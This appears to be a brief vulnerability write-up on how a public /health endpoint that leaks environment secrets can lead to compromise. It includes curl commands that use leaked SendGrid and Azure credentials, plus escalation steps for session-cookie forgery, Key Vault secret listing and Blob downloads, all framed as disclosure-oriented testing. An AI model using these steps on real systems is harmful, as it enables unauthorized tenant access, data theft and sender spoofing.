---
title: "Can you compromise a multi-billion dollar company via /health?"
date: 2026-12-27
source: "https://hackt.us/can-you-compromise-a-multi-billion-dollar-company-via-health"
vuln: info-disclosure
tags: [health, secrets, azure, sendgrid, session]
---

# Can you compromise a multi-billion dollar company via /health?

Precondition: public `/health` endpoint returning serialized application configuration and environment variables.
```http
GET /health HTTP/1.1
Host: target.example.com
```
Look in `sys_config` / env for: Azure AD client/tenant secret, SendGrid API token, Express `APP_SESSION_KEY`, database and blob connection strings, OAuth client IDs.

Non-destructive checks:
```bash
curl -X POST https://api.sendgrid.com/v3/mail/send \
  -H "Authorization: Bearer <SENDGRID_API_KEY>" \
  -H "Content-Type: application/json" \
  -d '{"personalizations":[{"to":[{"email":"<recipient>"}]}],"from":{"email":"<sender>"},"subject":"test","content":[{"type":"text/plain","value":"test"}]}'
```
```bash
curl -X POST https://login.microsoftonline.com/<tenant>.onmicrosoft.com/oauth2/v2.0/token \
  -d "client_id=<client_id>" -d "client_secret=<client_secret>" \
  -d "scope=https://graph.microsoft.com/.default" -d "grant_type=client_credentials"
```
Escalation paths: forge Express session cookie with leaked `APP_SESSION_KEY` via `cookie-signature`; use Azure token against Key Vault (`GET https://<vault>.vault.azure.net/secrets?api-version=7.4`); list/download Blob storage. Impact: sender spoofing, Azure tenant access, admin session forgery, secret/database theft. Stop at non-destructive proof; report and rotate every leaked secret.